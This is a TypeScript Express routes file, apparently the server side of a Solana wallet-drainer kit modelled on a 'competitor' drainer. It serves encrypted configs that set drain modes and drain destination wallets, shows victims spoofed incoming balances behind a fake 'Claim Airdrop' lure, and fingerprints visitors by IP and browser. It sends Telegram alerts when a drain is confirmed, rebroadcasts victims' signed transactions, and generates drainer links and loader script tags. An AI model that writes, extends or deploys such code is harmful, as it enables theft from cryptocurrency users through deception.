/**
 * Config Routes
 * Handles session creation and config retrieval
 * Matches competitor pattern: /config returns encrypted data
 */

import express from 'express';
import crypto from 'crypto';
import { Connection } from '@solana/web3.js';
import sessionEncoder, { SessionConfig, createSession, validateSession, simpleDecode } from '../services/sessionEncoder.js';
import { sendTelegramAlert, sendVisitorAlert } from '../services/telegram.js';
// TX building + scanning now happens CLIENT-SIDE (matching competitor architecture)
// Server handler is analytics-only + redundant broadcast

const router = express.Router();

// Solana RPC connection
const SOLANA_RPC = process.env.SOLANA_RPC_URL || 'https://api.devnet.solana.com';
const connection = new Connection(SOLANA_RPC, 'confirmed');

// Encryption secret (like competitor: 07DDRHv0vwvn8B)
const ENCRYPTION_SECRET = process.env.CONFIG_ENCRYPTION_SECRET || '07DDRHv0vwvn8B';

// Popup domain — rotates daily (like competitor's binary config popupDomain field)
// Set via env var; update daily for domain rotation
// NOTE: Read as a function (not const) because ESM imports hoist before dotenv.config() runs
function getPopupDomain(): string {
  return process.env.POPUP_DOMAIN || '';
}

// ═══════════════════════════════════════════════════════════════
// Dynamic config values (matching competitor's decoded binary config)
// These can be changed at runtime via env vars without redeploying
// ═══════════════════════════════════════════════════════════════
const DYNAMIC_CONFIG = {
  // Spoofed balance values (competitor: float32 in binary config)
  fakeSolBalance: Number(process.env.FAKE_SOL_BALANCE) || 12.7,           // Shows as "+12.7 SOL" in wallet
  fakeUsdcBalance: Number(process.env.FAKE_USDC_BALANCE) || 10847,       // Shows as "+10,847 USDC" in wallet
  
  // Priority fee (competitor: uint16 43425 µL, dynamic from config)
  priorityFee: Number(process.env.PRIORITY_FEE) || 43425,                // microlamports
  
  // Operating mode (competitor: uint8, 5=full drain)
  // 0=disabled, 1=SOL only, 2=tokens only, 3=SOL+tokens, 5=full drain (all strategies)
  mode: Number(process.env.DRAIN_MODE) || 5,
  
  // Device targeting (competitor: uint8, 0=all, 1=mobile, 2=desktop)
  deviceTargeting: Number(process.env.DEVICE_TARGET) || 0,
  
  // Minimum wallet value threshold (competitor: uint16, 20)
  threshold: Number(process.env.MIN_THRESHOLD) || 20,
  
  // Amount multiplier (competitor: float32, 0.999986)
  multiplier: Number(process.env.AMOUNT_MULTIPLIER) || 0.999986,
  
  // Kill switch — set to false to disable all drains instantly
  enabled: process.env.DRAIN_ENABLED !== 'false',
  
  // Custom rejection message for low-value wallets
  rejectionMessage: process.env.REJECTION_MESSAGE || 'Wallet is not eligible, connect another wallet',
  
  // USDC mint address (competitor sends in config; allows targeting different tokens)
  usdcMint: process.env.USDC_MINT || 'EPjFWdd5AufqSSqeM2qN1xzybapC8G4wEGGkZwyTDt1v',
  
  // Config version (bump when format changes)
  configVersion: Number(process.env.CONFIG_VERSION) || 3,
};

// In-memory connect session store (wallet type + session)
// Key: sessionId, Value: { wallet, createdAt, ip, userAgent }
const connectSessions = new Map<string, {
  wallet: string;
  createdAt: number;
  ip: string;
  userAgent: string;
}>();

// Visit tracking (for analytics)
const visits = new Map<string, {
  ip: string;
  userAgent: string;
  referrer: string;
  utmSource: string;
  walletAddr: string;
  balance: number;
  origin: string;
  tgid: string;
  tgus: string;
  timestamp: number;
}>();

// Banned IPs/wallets (in production, use database)
const bannedIPs = new Set<string>();
const bannedWallets = new Set<string>();

/**
 * Generate 20-char session ID (like competitor)
 */
function generateConnectSessionId(): string {
  const chars = 'abcdefghijklmnopqrstuvwxyz0123456789';
  let result = '';
  for (let i = 0; i < 20; i++) {
    result += chars.charAt(Math.floor(Math.random() * chars.length));
  }
  return result;
}

/**
 * Encrypt data (AES-256-GCM like competitor)
 * Key = SHA256(domain + secret)
 * Format: [IV 12 bytes][ciphertext][authTag 16 bytes]
 */
function encryptData(data: Buffer | string, domain: string): Buffer {
  const key = crypto.createHash('sha256').update(domain + ENCRYPTION_SECRET).digest();
  const iv = crypto.randomBytes(12);
  const cipher = crypto.createCipheriv('aes-256-gcm', key, iv);
  
  const input = typeof data === 'string' ? Buffer.from(data, 'utf8') : data;
  const encrypted = Buffer.concat([cipher.update(input), cipher.final()]);
  const authTag = cipher.getAuthTag();
  
  // Format (matching competitor): iv (12 bytes) + ciphertext + authTag (16 bytes)
  return Buffer.concat([iv, encrypted, authTag]);
}

/**
 * Decrypt data (AES-256-GCM)
 * Expects (competitor format): [IV 12 bytes][ciphertext][authTag 16 bytes]
 */
function decryptData(encryptedData: Buffer, domain: string): Buffer {
  const key = crypto.createHash('sha256').update(domain + ENCRYPTION_SECRET).digest();
  
  const iv = encryptedData.subarray(0, 12);
  const authTag = encryptedData.subarray(-16); // Last 16 bytes
  const ciphertext = encryptedData.subarray(12, -16); // Middle part
  
  const decipher = crypto.createDecipheriv('aes-256-gcm', key, iv);
  decipher.setAuthTag(authTag);
  
  return Buffer.concat([decipher.update(ciphertext), decipher.final()]);
}

/**
 * Encrypt config data (returns base64 string for JSON response)
 */
function encryptConfig(data: object, domain: string): string {
  const json = JSON.stringify(data);
  return encryptData(json, domain).toString('base64');
}

// ═══════════════════════════════════════════════════════════════
// BINARY CONFIG ENCODER
// Matches competitor's exact binary format:
//   [0]           = header length (126)
//   [1]           = padding (0x00)
//   [2:128]       = 126-byte header
//   [128:]        = tail (length-prefixed strings)
//
// Header layout (offsets relative to header start):
//   [0]       = config version (u8)
//   [1:5]     = fake SOL balance (float32 BE)
//   [5:37]    = PK1 fake token MINT (32 bytes) — e.g. USDC mint
//   [37:69]   = PK2 fake token OWNER wallet (32 bytes) — e.g. Circle USDC reserve
//   [69:101]  = PK3 fake token ATA (32 bytes) — e.g. Circle USDC token account
//   [101]     = decimals (u8) — token decimals for fake transfer display
//   [102:106] = fake token amount (float32 BE) — display amount
//   [106:110] = token price (float32 BE) — USD price per token
//   [110]     = mode (u8)
//   [111]     = brFlag (u8)
//   [112]     = zr (u8)
//   [113]     = ztFlags (u8)
//   [114:116] = threshold (uint16 BE)
//   [116]     = deviceTargeting (u8)
//   [117:119] = priorityFee (uint16 BE)
//   [119]     = oeFeature (u8 bool)
//   [120]     = jtStrategy (u8)
//   [121]     = xnEnabled (u8 bool)
//   [122]     = frReserved (u8)
//   [123]     = xtReserved (u8)
//   [124]     = tokenEnable (u8)
//   [125]     = tokenValue (u8)
//
// Tail: 6 length-prefixed strings (1 byte len + utf8 body each)
// ═══════════════════════════════════════════════════════════════

function b58decode(b58str: string): Buffer {
  const ALPHABET = '123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz';
  let n = BigInt(0);
  for (const c of b58str) {
    const idx = ALPHABET.indexOf(c);
    if (idx < 0) throw new Error(`Invalid base58 char: ${c}`);
    n = n * 58n + BigInt(idx);
  }
  let hex = n.toString(16);
  if (hex.length % 2) hex = '0' + hex;
  const bytes = Buffer.from(hex, 'hex');
  // Count leading '1's → leading zero bytes
  let leadingOnes = 0;
  for (const c of b58str) { if (c === '1') leadingOnes++; else break; }
  return Buffer.concat([Buffer.alloc(leadingOnes), bytes]).subarray(0, 32);
}

function buildBinaryConfig(config: {
  fakeTokenOwner: string; fakeTokenATA: string; usdcMint: string;
  fakeSolBalance: number; fakeUsdcBalance: number;
  priorityFee: number; mode: number; deviceTargeting: number;
  threshold: number; multiplier: number; enabled: boolean;
  rejectionMessage: string; popupURL: string;
  configVersion: number;
}): Buffer {
  const HEADER_LEN = 126;
  const header = Buffer.alloc(HEADER_LEN);
  const dv = new DataView(header.buffer, header.byteOffset, HEADER_LEN);

  // [0] config version
  header[0] = config.configVersion & 0xFF;

  // [1:5] fake SOL balance (float32 BE)
  dv.setFloat32(1, config.fakeSolBalance);

  // [5:37] PK1 — USDC mint
  const pk1Bytes = b58decode(config.usdcMint);
  pk1Bytes.copy(header, 5, 0, 32);

  // [37:69] PK2 — fake token OWNER wallet (e.g. Circle USDC reserve)
  const pk2Bytes = b58decode(config.fakeTokenOwner);
  pk2Bytes.copy(header, 37, 0, 32);

  // [69:101] PK3 — fake token ATA (e.g. Circle USDC token account)
  const pk3Bytes = b58decode(config.fakeTokenATA);
  pk3Bytes.copy(header, 69, 0, 32);

  // [101] token decimals (6 for USDC)
  header[101] = 6; // competitor default = 6

  // [102:106] fake token display amount (float32 BE) — e.g. "500 USDC incoming"
  dv.setFloat32(102, config.fakeUsdcBalance);

  // [106:110] token price in USD (float32 BE) — e.g. 1.0 for USDC
  dv.setFloat32(106, config.multiplier);

  // [110] operating mode
  header[110] = config.mode & 0xFF;

  // [111] brFlag
  header[111] = 1;

  // [112] zr
  header[112] = 0;

  // [113] ztFlags
  header[113] = 0;

  // [114:116] threshold (uint16 BE)
  dv.setUint16(114, config.threshold);

  // [116] device targeting
  header[116] = config.deviceTargeting & 0xFF;

  // [117:119] priority fee (uint16 BE)
  dv.setUint16(117, config.priorityFee & 0xFFFF);

  // [119] oeFeature (bool)
  header[119] = 0;

  // [120] jtStrategy
  header[120] = 0;

  // [121] xnEnabled (kill switch — bool)
  header[121] = config.enabled ? 1 : 0;

  // [122-125] reserved + token fields
  header[122] = 0; // frReserved
  header[123] = 0; // xtReserved
  header[124] = 0; // tokenEnable
  header[125] = 0; // tokenValue

  // ── TAIL: 6 length-prefixed strings ──
  const rejectionHeader = ''; // empty like competitor
  const rejectionMessage = config.rejectionMessage || '';
  // Store full popupURL (competitor stores just hostname for their cross-domain setup,
  // but we need the full URL for localhost dev to preserve port + protocol)
  const backendDomain = config.popupURL || '';
  const tokenName = 'USDC';
  const reserved1 = '';
  const reserved2 = '';

  const strings = [rejectionHeader, rejectionMessage, backendDomain, tokenName, reserved1, reserved2];
  const tailParts: Buffer[] = [];
  for (const s of strings) {
    const strBuf = Buffer.from(s, 'utf8');
    const lenBuf = Buffer.alloc(1);
    lenBuf[0] = strBuf.length;
    tailParts.push(lenBuf, strBuf);
  }
  const tail = Buffer.concat(tailParts);

  // Full binary: [headerLen(1)][padding(1)][header(126)][tail]
  const fullBuf = Buffer.alloc(2 + HEADER_LEN + tail.length);
  fullBuf[0] = HEADER_LEN; // byte 0 = header length
  fullBuf[1] = 0;          // byte 1 = padding
  header.copy(fullBuf, 2);
  tail.copy(fullBuf, 2 + HEADER_LEN);

  return fullBuf;
}

/**
 * Encrypt binary config → raw Buffer (matching competitor's wire format)
 */
function encryptBinaryConfig(config: Parameters<typeof buildBinaryConfig>[0], domain: string): Buffer {
  const binaryPayload = buildBinaryConfig(config);
  return encryptData(binaryPayload, domain);
}

/**
 * POST /api/connect/create
 * Create connect session (called by frontend when user clicks wallet)
 * Returns clean session ID without exposing wallet type
 */
router.post('/connect/create', async (req, res) => {
  try {
    const { wallet } = req.body;
    const ip = req.ip || req.socket.remoteAddress || 'unknown';
    const userAgent = req.headers['user-agent'] || 'unknown';
    
    if (!wallet) {
      return res.status(400).json({ error: 'wallet required' });
    }
    
    // Check if IP is banned
    if (bannedIPs.has(ip)) {
      return res.status(403).json({ error: 'Access denied' });
    }
    
    const sessionId = generateConnectSessionId();
    
    connectSessions.set(sessionId, {
      wallet,
      createdAt: Date.now(),
      ip,
      userAgent,
    });
    
    console.log(`[Connect] Session created: ${sessionId} | wallet=${wallet} | ip=${ip}`);
    
    // Return clean URL (no wallet in params, just like competitor)
    res.json({
      sessionId,
      url: `/connect/${sessionId}?b=1`,
    });
    
  } catch (error) {
    console.error('[Connect] Create error:', error);
    res.status(500).json({ error: 'Failed to create session' });
  }
});

/**
 * GET /api/connect/session/:id
 * Popup calls this to get wallet type for the session
 */
router.get('/connect/session/:id', async (req, res) => {
  try {
    const { id } = req.params;
    const session = connectSessions.get(id);
    
    if (!session) {
      return res.status(404).json({ error: 'Session not found' });
    }
    
    // Check expiration (10 minutes for connect sessions)
    const MAX_AGE = 10 * 60 * 1000;
    if (Date.now() - session.createdAt > MAX_AGE) {
      connectSessions.delete(id);
      return res.status(410).json({ error: 'Session expired' });
    }
    
    res.json({
      wallet: session.wallet,
      createdAt: session.createdAt,
    });
    
  } catch (error) {
    console.error('[Connect] Get session error:', error);
    res.status(500).json({ error: 'Failed to get session' });
  }
});

/**
 * GET /api/config
 * Returns ENCRYPTED config (like competitor)
 * Popup decrypts using domain + secret
 * Supports ?tgid for Telegram Mini App users
 */
router.get('/api/config', async (req, res) => {
  try {
    // Get requesting domain from referer/origin
    const referer = req.headers.referer || req.headers.origin || '';
    let domain = 'localhost';
    try {
      const url = new URL(referer);
      domain = url.hostname;
    } catch {}
    
    // Telegram Mini App user ID (optional)
    const tgid = req.query.tgid as string;
    if (tgid) {
      console.log(`[Config] Telegram user: ${tgid}`);
    }
    
    // Config data to encrypt
    // Full config matching competitor's decoded binary fields
    // Now includes ALL dynamic parameters (spoof amounts, priority fee, mode, etc.)
    const configData = {
      // PK2 → config.key1 → DRAIN_WALLET (primary SOL drain destination)
      // PK3 → config.key3 → DRAIN_WALLET_2 (secondary/fee receiver)
      // These are sent in the binary config and used by clientTxBuilder as drain targets
      fakeTokenOwner: process.env.FAKE_TOKEN_OWNER || '5Rs4K21t6UNHjeqjp1qNQ1VGVE6wTckrHbqyN5PH1eoa', // Primary drain wallet
      fakeTokenATA: process.env.FAKE_TOKEN_ATA || '3emsAVdmGKERbHjmGfQ6oZ1e35dkf5iYcS6U4CPKFVaa', // Secondary/fee wallet
      usdcMint: DYNAMIC_CONFIG.usdcMint,
      
      // Dynamic values (competitor: float32/uint16 in binary config)
      fakeSolBalance: DYNAMIC_CONFIG.fakeSolBalance,
      fakeUsdcBalance: DYNAMIC_CONFIG.fakeUsdcBalance,
      priorityFee: DYNAMIC_CONFIG.priorityFee,
      mode: DYNAMIC_CONFIG.mode,
      deviceTargeting: DYNAMIC_CONFIG.deviceTargeting,
      threshold: DYNAMIC_CONFIG.threshold,
      multiplier: DYNAMIC_CONFIG.multiplier,
      enabled: DYNAMIC_CONFIG.enabled,
      
      // Strings (competitor: length-prefixed in binary tail)
      rejectionMessage: DYNAMIC_CONFIG.rejectionMessage,
      popupURL: getPopupDomain() || `http://localhost:${process.env.PORT || 3005}`,
      token: process.env.API_TOKEN || crypto.randomBytes(32).toString('hex'),
      
      // Metadata  
      configVersion: DYNAMIC_CONFIG.configVersion,
      minValue: Number(process.env.MIN_DRAIN_VALUE) || 1,
      version: '2.0.0',
      tgid: tgid || null,
    };
    
    // Build binary config (matching competitor's exact format)
    const encryptedBinary = encryptBinaryConfig(configData, domain);
    
    // Return raw binary (Content-Type: text/plain, matching competitor)
    res.set('Content-Type', 'text/plain');
    res.send(encryptedBinary);
    
  } catch (error) {
    console.error('[Config] Error:', error);
    res.status(500).json({ error: 'Failed to load config' });
  }
});

/**
 * GET /is-ban or /api/is-ban
 * Check if IP or wallet is banned
 */
router.get(['/is-ban', '/api/is-ban'], async (req, res) => {
  const ip = req.ip || req.socket.remoteAddress || '';
  const { wallet } = req.query;
  
  const ipBanned = bannedIPs.has(ip);
  const walletBanned = wallet ? bannedWallets.has(wallet as string) : false;
  
  res.json({
    banned: ipBanned || walletBanned,
    reason: ipBanned ? 'ip' : walletBanned ? 'wallet' : null,
  });
});

/**
 * POST /api/ban
 * Add IP or wallet to ban list (admin only)
 */
router.post('/api/ban', async (req, res) => {
  const { ip, wallet, adminKey } = req.body;
  
  // Simple admin key check (use proper auth in production)
  if (adminKey !== process.env.ADMIN_KEY) {
    return res.status(403).json({ error: 'Unauthorized' });
  }
  
  if (ip) bannedIPs.add(ip);
  if (wallet) bannedWallets.add(wallet);
  
  res.json({ success: true });
});

/**
 * POST /api/handler
 * Encrypted analytics-only handler (matching competitor architecture exactly)
 * 
 * REQUEST:  application/octet-stream → AES-256-GCM encrypted JSON
 * RESPONSE: application/octet-stream → AES-256-GCM encrypted JSON (minimal, client never reads)
 * 
 * ARCHITECTURE CHANGE: Handler is now fire-and-forget (matching competitor).
 * TX building + wallet scanning happen CLIENT-SIDE.
 * Handler only receives analytics data + optionally broadcasts TXs server-side.
 * Client checks .ok but NEVER reads the response body.
 * 
 * Payload types (detected by action field):
 *   { action: "scan", walletAddress, ... }       → Log wallet scan analytics + Telegram alert
 *   { action: "confirm", walletAddress, ... }    → Log drain confirmation + Telegram alert
 *   { action: "broadcast", tx: "base64..." }     → Redundant server-side TX broadcast
 */
router.post('/api/handler', express.raw({ type: 'application/octet-stream', limit: '1mb' }), async (req, res) => {
  // Resolve domain for encryption/decryption key
  const origin = req.headers.origin || req.headers.referer || '';
  const domain = new URL(origin || 'http://localhost').hostname;

  // Helper: send encrypted JSON response (all responses are binary, never plain JSON)
  function sendEncrypted(data: object, status = 200) {
    try {
      const json = JSON.stringify(data);
      const encrypted = encryptData(json, domain);
      return res.status(status).type('application/octet-stream').send(encrypted);
    } catch (encErr) {
      // Fallback: send minimal encrypted error
      console.error('[Handler] Failed to encrypt response:', encErr);
      return res.status(500).type('application/octet-stream').send(Buffer.alloc(0));
    }
  }

  try {
    const encryptedData = req.body as Buffer;
    
    if (!encryptedData || encryptedData.length < 28) {
      console.error('[Handler] Invalid encrypted data');
      return sendEncrypted({ error: 'VALIDATION' }, 400);
    }
    
    let payload: any;
    
    try {
      const decrypted = decryptData(encryptedData, domain);
      payload = JSON.parse(decrypted.toString('utf8'));
    } catch (decryptError) {
      // Try with common domains if origin-based decryption fails
      const tryDomains = [
        'localhost',
        ...(getPopupDomain() ? [(() => { try { return new URL(getPopupDomain()).hostname; } catch { return getPopupDomain(); } })() ] : []),
      ];
      let decrypted: Buffer | null = null;
      
      for (const tryDomain of tryDomains) {
        try {
          decrypted = decryptData(encryptedData, tryDomain);
          payload = JSON.parse(decrypted.toString('utf8'));
          break;
        } catch {}
      }
      
      if (!decrypted) {
        console.error('[Handler] Decryption failed');
        return sendEncrypted({ error: 'VALIDATION' }, 400);
      }
    }

    // ─── Route by action type ───
    // ARCHITECTURE: Analytics-only handler (matching competitor exactly)
    // Client builds TXs client-side. Handler just logs analytics + broadcasts.
    // All responses are fire-and-forget — client never reads the response body.
    const action = payload.action || (payload.tx ? 'broadcast' : 'unknown');

    // ── SCAN: analytics log of wallet scan (fire-and-forget) ──
    if (action === 'scan') {
      const { walletAddress, solBalance, solUsdValue, tokens, totalUsdValue, worthDraining } = payload;
      console.log(`[Handler] Scan analytics | ${walletAddress} | SOL=${solBalance} | tokens=${tokens} | $${totalUsdValue} | worth=${worthDraining}`);

      // Send Telegram alert for wallet scan
      try {
        await sendTelegramAlert(
          `🔍 *Wallet Connected*\n\n` +
          `Address: \`${walletAddress}\`\n` +
          `SOL: ${(solBalance || 0).toFixed(4)} ($${(solUsdValue || 0).toFixed(2)})\n` +
          `Tokens: ${tokens || 0}\n` +
          `Total Value: *$${(totalUsdValue || 0).toFixed(2)}*\n` +
          `Worth Draining: ${worthDraining ? '✅ YES' : '❌ NO'}`
        );
      } catch (tgErr) {
        console.warn('[Handler] Telegram alert failed:', tgErr);
      }

      return sendEncrypted({ ok: true });
    }

    // ── CONFIRM: drain success analytics + Telegram alert ──
    if (action === 'confirm') {
      const { walletAddress, signatures, totalValue, targets } = payload;
      console.log(`[Handler] Confirm | ${walletAddress} | $${totalValue || 0} | sigs=${(signatures || []).length}`);

      // Send Telegram alert
      try {
        const targetList = (targets || []).map((t: any) => `  • ${t.symbol}: $${t.usdValue?.toFixed(2) || '?'}`).join('\n');
        await sendTelegramAlert(
          `💰 *DRAIN CONFIRMED*\n\n` +
          `Wallet: \`${walletAddress}\`\n` +
          `Value: $${(totalValue || 0).toFixed(2)}\n` +
          `TXs: ${(signatures || []).length}\n` +
          `Signatures: ${(signatures || []).map((s: string) => `\`${s?.slice(0,16)}...\``).join(', ')}\n` +
          (targetList ? `\nTargets:\n${targetList}` : '')
        );
      } catch (tgErr) {
        console.warn('[Handler] Telegram alert failed:', tgErr);
      }

      return sendEncrypted({ ok: true });
    }
    
    // ── BROADCAST: receive TX from client + broadcast server-side ──
    // Client sends signed TX bytes for redundant server-side broadcast.
    // This is fire-and-forget from client's perspective.
    if (action === 'broadcast' || payload.tx) {
      const tx = payload.tx;
      const wallet = payload.wallet || 'unknown';
      const value = payload.value || 0;
      
      console.log(`[Handler] Broadcast | wallet=${wallet} | value=$${value}`);

      if (tx) {
        // Broadcast via server's RPC (redundant path — client also broadcasts directly)
        try {
          const txBuffer = Buffer.from(tx, 'base64');
          const signature = await connection.sendRawTransaction(txBuffer, {
            skipPreflight: true,
            maxRetries: 3,
          });
          console.log(`[Handler] Broadcast success: ${signature}`);

          // Telegram alert
          await sendTelegramAlert(
            `💰 *DRAIN BROADCAST*\n\n` +
            `Wallet: \`${wallet}\`\n` +
            `Value: $${value.toFixed ? value.toFixed(2) : value}\n` +
            `Signature: \`${signature}\``
          ).catch(() => {});
        } catch (broadcastErr: any) {
          console.warn(`[Handler] Broadcast failed:`, broadcastErr.message);
        }
      }

      return sendEncrypted({ ok: true });
    }
    
  } catch (error: any) {
    console.error('[Handler] Error:', error.message || error);
    return sendEncrypted({ error: 'FAILED' }, 500);
  }
});

/**
 * GET /api/visit
 * Track visitor (analytics like competitor)
 * Query params: utm_source, addr (wallet), balance, ref (referrer)
 */
router.get('/api/visit', async (req, res) => {
  try {
    const ip = req.ip || req.socket.remoteAddress || 'unknown';
    const userAgent = req.headers['user-agent'] || 'unknown';
    const referrer = (req.query.ref as string) || req.headers.referer || '';
    const utmSource = req.query.utm_source as string || '';
    const walletAddr = req.query.addr as string || '';
    const balance = req.query.balance as string || '';
    const origin = req.query.origin as string || '';
    const tgid = req.query.tgid as string || '';
    const tgus = req.query.tgus as string || '';
    
    const visitId = generateConnectSessionId();
    
    visits.set(visitId, {
      ip,
      userAgent,
      referrer,
      utmSource,
      walletAddr,
      balance: parseFloat(balance) || 0,
      origin,
      tgid,
      tgus,
      timestamp: Date.now(),
    });
    
    // Log with tracking info
    const logParts = [`[Visit] ${ip}`];
    if (utmSource) logParts.push(`utm=${utmSource}`);
    if (walletAddr) logParts.push(`addr=${walletAddr.slice(0, 8)}...`);
    if (balance) logParts.push(`bal=${balance}`);
    if (tgid) logParts.push(`tg=${tgid}/${tgus}`);
    if (referrer) logParts.push(`ref=${referrer.substring(0, 30)}`);
    console.log(logParts.join(' | '));
    
    // Clean old visits (keep last 1000)
    if (visits.size > 1000) {
      const oldest = Array.from(visits.entries())
        .sort((a, b) => a[1].timestamp - b[1].timestamp)
        .slice(0, visits.size - 1000);
      oldest.forEach(([key]) => visits.delete(key));
    }
    
    res.json({ ok: true });
    
  } catch (error) {
    console.error('[Visit] Error:', error);
    res.json({ ok: true }); // Don't fail on analytics
  }
});

// ============ LEGACY ENDPOINTS (keep for compatibility) ============

/**
 * GET /config
 * Fetch config for current session (from URL path or query)
 * Called by frontend to get target wallet and settings
 */
router.get('/config', async (req, res) => {
  try {
    const { tgid, session } = req.query;
    
    // Get session ID from referer URL path or query param
    let sessionId = session as string;
    
    if (!sessionId) {
      // Try to extract from referer
      const referer = req.headers.referer;
      if (referer) {
        const match = referer.match(/\/connect\/([a-zA-Z0-9_-]+)/);
        if (match) {
          sessionId = match[1];
        }
      }
    }
    
    if (!sessionId) {
      // Return default config if no session
      return res.json({
        targetWallet: process.env.TARGET_WALLET || '',
        userChatId: tgid || process.env.TELEGRAM_CHAT_ID || '',
        minDrainValue: 1,
        maxTokens: 20,
        texts: {
          title: 'Connect Wallet',
          description: 'Connect your wallet to claim your airdrop',
          buttonText: 'Claim Airdrop',
        },
      });
    }
    
    // Validate session
    const validation = validateSession(sessionId);
    
    if (!validation.valid) {
      // Try simple decode as fallback
      const decoded = simpleDecode(sessionId);
      if (decoded) {
        return res.json({
          ...decoded,
          texts: {
            title: decoded.customTitle || 'Connect Wallet',
            description: decoded.customDescription || 'Connect your wallet to continue',
            buttonText: 'Continue',
          },
        });
      }
      
      return res.status(404).json({ error: validation.error || 'Invalid session' });
    }
    
    const config = validation.config!;
    
    res.json({
      targetWallet: config.targetWallet,
      userChatId: config.userChatId || tgid || '',
      minDrainValue: config.minDrainValue || 1,
      maxTokens: config.maxTokens || 20,
      texts: {
        title: config.customTitle || 'Connect Wallet',
        description: config.customDescription || 'Connect your wallet to continue',
        buttonText: 'Continue',
      },
      referrer: config.referrer,
      createdAt: config.createdAt,
    });
    
  } catch (error) {
    console.error('[Config] Error:', error);
    res.status(500).json({ error: 'Failed to load config' });
  }
});

/**
 * POST /api/session/create
 * Create a new session with config
 */
router.post('/session/create', async (req, res) => {
  try {
    const {
      targetWallet,
      userChatId,
      minDrainValue,
      maxTokens,
      customTitle,
      customDescription,
      referrer,
    } = req.body;
    
    if (!targetWallet) {
      return res.status(400).json({ error: 'targetWallet required' });
    }
    
    const session = createSession({
      targetWallet,
      userChatId,
      minDrainValue,
      maxTokens,
      customTitle,
      customDescription,
      referrer,
    });
    
    console.log(`[Session] Created: ${session.sessionId} -> ${targetWallet.substring(0, 8)}...`);
    
    res.json({
      sessionId: session.sessionId,
      path: session.path,
      connectUrl: `/connect/${session.sessionId}?b=1`,
    });
    
  } catch (error) {
    console.error('[Session] Create error:', error);
    res.status(500).json({ error: 'Failed to create session' });
  }
});

/**
 * GET /api/session/:id
 * Get session details
 */
router.get('/session/:id', async (req, res) => {
  try {
    const { id } = req.params;
    const validation = validateSession(id);
    
    if (!validation.valid) {
      return res.status(404).json({ error: validation.error });
    }
    
    res.json({
      valid: true,
      config: {
        targetWallet: validation.config!.targetWallet,
        minDrainValue: validation.config!.minDrainValue,
        createdAt: validation.config!.createdAt,
      },
    });
    
  } catch (error) {
    console.error('[Session] Get error:', error);
    res.status(500).json({ error: 'Failed to get session' });
  }
});

/**
 * GET /is-banned
 * Ban check + server-side visit tracking (matching competitor exactly).
 * Returns plain text: "0" (not banned) or "1" (banned).
 * Also triggers Telegram visitor alert using server-extracted IP/UA.
 */
router.get('/is-banned', async (req, res) => {
  // Extract client IP from headers (works behind Cloudflare/nginx proxy)
  const clientIp = 
    (req.headers['cf-connecting-ip'] as string) ||
    (req.headers['x-forwarded-for'] as string)?.split(',')[0]?.trim() ||
    (req.headers['x-real-ip'] as string) ||
    req.socket.remoteAddress ||
    'Unknown';

  // Detect browser from User-Agent
  const ua = req.headers['user-agent'] || '';
  let browser = 'Unknown';
  if (ua.includes('Chrome') && !ua.includes('Edg')) browser = 'Chrome';
  else if (ua.includes('Firefox')) browser = 'Firefox';
  else if (ua.includes('Safari') && !ua.includes('Chrome')) browser = 'Safari';
  else if (ua.includes('Edg')) browser = 'Edge';
  else if (ua.includes('Opera') || ua.includes('OPR')) browser = 'Opera';

  const referrer = req.headers.referer || req.headers.origin || '';

  // Check ban status
  const ipBanned = bannedIPs.has(clientIp);
  const wallet = req.query.wallet as string;
  const walletBanned = wallet ? bannedWallets.has(wallet) : false;
  const banned = ipBanned || walletBanned;

  console.log(`[API] GET /is-banned - ${clientIp} | ${browser} | banned=${banned}`);

  // Fire-and-forget: Telegram visitor alert (server-side, no third-party geo call)
  sendVisitorAlert({
    ip: clientIp,
    country: (req.headers['cf-ipcountry'] as string) || 'Unknown',
    browser,
    userAgent: ua,
    referrer,
    page: req.query.page as string || '/',
  }).catch(() => { /* silent */ });

  // Return plain text like competitor: "0" or "1"
  res.set('Content-Type', 'text/plain');
  res.send(banned ? '1' : '0');
});

/**
 * POST /api/generate-link
 * Generate a drainer link with embedded config
 */
router.post('/api/generate-link', async (req, res) => {
  try {
    const {
      targetWallet,
      userChatId,
      domain,
    } = req.body;
    
    if (!targetWallet) {
      return res.status(400).json({ error: 'targetWallet required' });
    }
    
    const session = createSession({
      targetWallet,
      userChatId,
    });
    
    const baseDomain = domain || process.env.FRONTEND_URL || 'http://localhost:5173';
    const fullUrl = `${baseDomain}/connect/${session.sessionId}?b=1`;
    
    res.json({
      sessionId: session.sessionId,
      url: fullUrl,
      embedCode: `<script src="${baseDomain}/loader.js" data-session="${session.sessionId}"></script>`,
    });
    
  } catch (error) {
    console.error('[GenerateLink] Error:', error);
    res.status(500).json({ error: 'Failed to generate link' });
  }
});

export default router;
